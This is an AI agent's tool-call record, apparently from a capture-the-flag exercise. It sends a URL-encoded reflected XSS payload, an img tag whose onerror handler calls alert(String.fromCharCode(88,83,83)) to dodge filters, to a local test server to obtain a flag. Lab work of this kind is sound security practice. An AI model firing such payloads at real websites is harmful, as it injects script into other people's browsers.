# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"测试无分号形式 alert(String.fromCharCode(88,83,83)) 是否能通过 PhantomJS 校验取得 flag","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"keyword":"flag{","packet":"GET /page?name=1%3E%3Cimg%20src%3Dx%20onerror%3D%22alert(String.fromCharCode(88,83,83))%22%3E HTTP/1.1\r\nHost: 127.0.0.1:33078\r\n\r\n","timeout":25},"identifier":"http_trigger_flag_v3"}
```

